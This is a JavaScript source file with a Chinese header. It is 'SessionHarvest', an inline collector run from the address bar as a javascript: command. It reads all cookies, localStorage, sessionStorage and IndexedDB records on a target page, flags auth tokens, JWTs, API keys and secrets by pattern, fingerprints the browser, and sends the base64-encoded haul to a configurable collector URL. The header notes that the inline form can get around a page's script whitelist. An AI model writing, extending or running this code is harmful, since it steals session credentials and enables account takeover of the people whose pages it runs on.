/* ===========================================================================
 * harvest-inline.js —— SessionHarvest 目标页内联采集器
 * ---------------------------------------------------------------------------
 * 用途：在「没有扩展、没有书签、不能安装任何辅助组件」的云电脑里，
 *       让用户在目标标签页的地址栏执行一条 javascript: 指令，
 *       就地读出该页可见的 Cookie / localStorage / sessionStorage / IndexedDB，
 *       并把结果送回采集台页面。
 *
 * 两种投放方式：
 *   1) 轻量版：指令只负责 <script src> 加载本文件（本文件在目标页上下文执行）
 *   2) 自包含版：本文件源码整段内联进 javascript: 指令（不依赖外部脚本，
 *      可绕过目标页 script-src 白名单，但指令更长）
 *
 * ⚠️ 重要约定：除本文件头这段注释外，【文件体内不得出现任何注释】。
 *    浏览器把粘贴进地址栏的换行折成空格，若体内存在行注释（//），
 *    后面所有代码都会被注释掉；块注释跨行同理。
 *    每条语句必须以分号结尾。
 *
 * 暴露：window.SessionHarvestInline = { harvest, deliver, version }
 *    若页面预先设置了 window.__SH_INLINE_DELIVER = { collector: '...' }，
 *    本文件加载后会自动采集并回传。
 * =========================================================================== */
(function () {
  'use strict';

  var TOKEN_KEY = /(^|[_\-.])(access|refresh|id|user|bearer|session|csrf|xsrf|oauth|auth)?_?token|jwt|authorization|credential|secret|sessionid|authtoken|api[-_]?key|access[-_]?key|sign(ature)?/i;
  var COOKIE_KEY = /token|jwt|auth|session|sid$|refresh|csrf|xsrf|secret|credential|^_|remember/i;
  var JWT_RE = /^[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}$/;

  function readStorage(s) {
    var o = {};
    try {
      for (var i = 0; i < s.length; i++) {
        var k = s.key(i);
        o[k] = s.getItem(k);
      }
    } catch (e) {}
    return o;
  }

  function parseCookie(str) {
    var o = {};
    var parts = String(str || '').split(';');
    for (var i = 0; i < parts.length; i++) {
      var kv = parts[i].split('=');
      var k = kv.shift();
      if (k && k.trim()) {
        o[k.trim()] = kv.join('=');
      }
    }
    return o;
  }

  function readEnv() {
    try {
      return {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        languages: navigator.languages,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        timezoneOffset: new Date().getTimezoneOffset(),
        screen: {
          width: screen.width,
          height: screen.height,
          availWidth: screen.availWidth,
          availHeight: screen.availHeight,
          colorDepth: screen.colorDepth,
          devicePixelRatio: devicePixelRatio,
        },
        hardwareConcurrency: navigator.hardwareConcurrency,
        deviceMemory: navigator.deviceMemory,
        maxTouchPoints: navigator.maxTouchPoints,
        webdriver: navigator.webdriver,
      };
    } catch (e) {
      return null;
    }
  }

  function isCred(src, key, value) {
    var s = String(value == null ? '' : value);
    var byKey = src === 'cookie' ? COOKIE_KEY.test(key) : TOKEN_KEY.test(key);
    return byKey || JWT_RE.test(s);
  }

  function collectIndexedDB(limit) {
    return new Promise(function (resolve) {
      var out = [];
      var settled = false;
      var done = function (v) {
        if (!settled) {
          settled = true;
          resolve(v);
        }
      };
      if (!self.indexedDB || !indexedDB.databases) {
        done(out);
        return;
      }
      indexedDB.databases().then(async function (dbs) {
        var jobs = dbs.map(async function (db) {
          var rec = { name: db.name, version: db.version, stores: [] };
          try {
            var dbreq = indexedDB.open(db.name);
            var dbh = await new Promise(function (res, rej) {
              dbreq.onsuccess = function () {
                res(dbreq.result);
              };
              dbreq.onerror = function () {
                rej(dbreq.error);
              };
            });
            var names = dbh.objectStoreNames;
            for (var i = 0; i < names.length; i++) {
              var st = { name: names[i], count: 0, records: [] };
              try {
                var tx = dbh.transaction(names[i], 'readonly');
                var gq = tx.objectStore(names[i]).getAll();
                var vals = await new Promise(function (res, rej) {
                  gq.onsuccess = function () {
                    res(gq.result || []);
                  };
                  gq.onerror = function () {
                    rej(gq.error);
                  };
                });
                st.count = vals.length;
                st.records = vals.slice(0, limit);
              } catch (e) {
                st.error = String(e);
              }
              rec.stores.push(st);
            }
            dbh.close();
          } catch (e) {
            rec.error = String(e);
          }
          return rec;
        });
        var all = await Promise.all(jobs);
        out = all;
        done(out);
      }).catch(function (e) {
        done(out);
      });
    });
  }

  function countHits(p) {
    var n = 0;
    var scan = function (obj, src) {
      for (var k in obj || {}) {
        if (isCred(src, k, obj[k])) {
          n++;
        }
      }
    };
    scan(p.localStorage, 'ls');
    scan(p.sessionStorage, 'ss');
    scan(p.cookies, 'cookie');
    for (var i = 0; i < (p.indexedDB || []).length; i++) {
      var db = p.indexedDB[i];
      var stores = db.stores || [];
      for (var j = 0; j < stores.length; j++) {
        var recs = stores[j].records || [];
        for (var k2 = 0; k2 < recs.length; k2++) {
          if (recs[k2] && typeof recs[k2] === 'object') {
            scan(recs[k2], 'idb');
          }
        }
      }
    }
    return n;
  }

  async function harvest() {
    var base = {
      url: location.href,
      title: document.title,
      origin: location.origin,
      at: new Date().toISOString(),
      userAgent: navigator.userAgent,
      localStorage: readStorage(localStorage),
      sessionStorage: readStorage(sessionStorage),
      cookie: document.cookie,
      cookies: parseCookie(document.cookie),
      env: readEnv(),
      indexedDB: [],
      idbState: 'skipped',
      source: 'inline-web',
    };
    try {
      base.idbState = 'loading';
      base.indexedDB = await collectIndexedDB(200);
      base.idbState = 'done';
    } catch (e) {
      base.idbState = 'error: ' + String(e);
    }
    base.hitCount = countHits(base);
    return base;
  }

  function encodeBase64(str) {
    try {
      return btoa(String.fromCharCode.apply(null, new TextEncoder().encode(str)));
    } catch (e) {
      try {
        return btoa(unescape(encodeURIComponent(str)));
      } catch (e2) {
        return '';
      }
    }
  }

  function deliver(data) {
    var cfg = window.__SH_INLINE_DELIVER || {};
    var collector = cfg.collector || '';
    var envelope = { source: 'sessionharvest-inline', at: new Date().toISOString(), data: data };
    if (cfg.mode === 'console') {
      try { console.log('[SessionHarvest] ' + JSON.stringify(envelope)); } catch (e) {}
      try { document.title = '[SH] 已采集 ' + ((data && data.hitCount) || 0) + ' 项'; } catch (e) {}
      return { ok: true, via: 'console' };
    }
    var b64 = encodeBase64(JSON.stringify(envelope));
    var hash = String.fromCharCode(35);
    var url = collector + hash + 'd=' + encodeURIComponent(b64);
    try {
      var w = window.open(url, '_blank');
      if (w) {
        return { ok: true, via: 'popup', url: url };
      }
    } catch (e) {}
    try {
      location.href = url;
      return { ok: true, via: 'navigate', url: url };
    } catch (e) {}
    return { ok: false, via: 'none', url: url };
  }

  window.SessionHarvestInline = { harvest: harvest, deliver: deliver, version: '1.0.0' };

  if (window.__SH_INLINE_DELIVER) {
    try {
      harvest().then(function (d) {
        window.__SH_INLINE_LAST = deliver(d);
      }).catch(function (e) {
        window.__SH_INLINE_LAST = { ok: false, error: String(e) };
      });
    } catch (e) {}
  }
})();
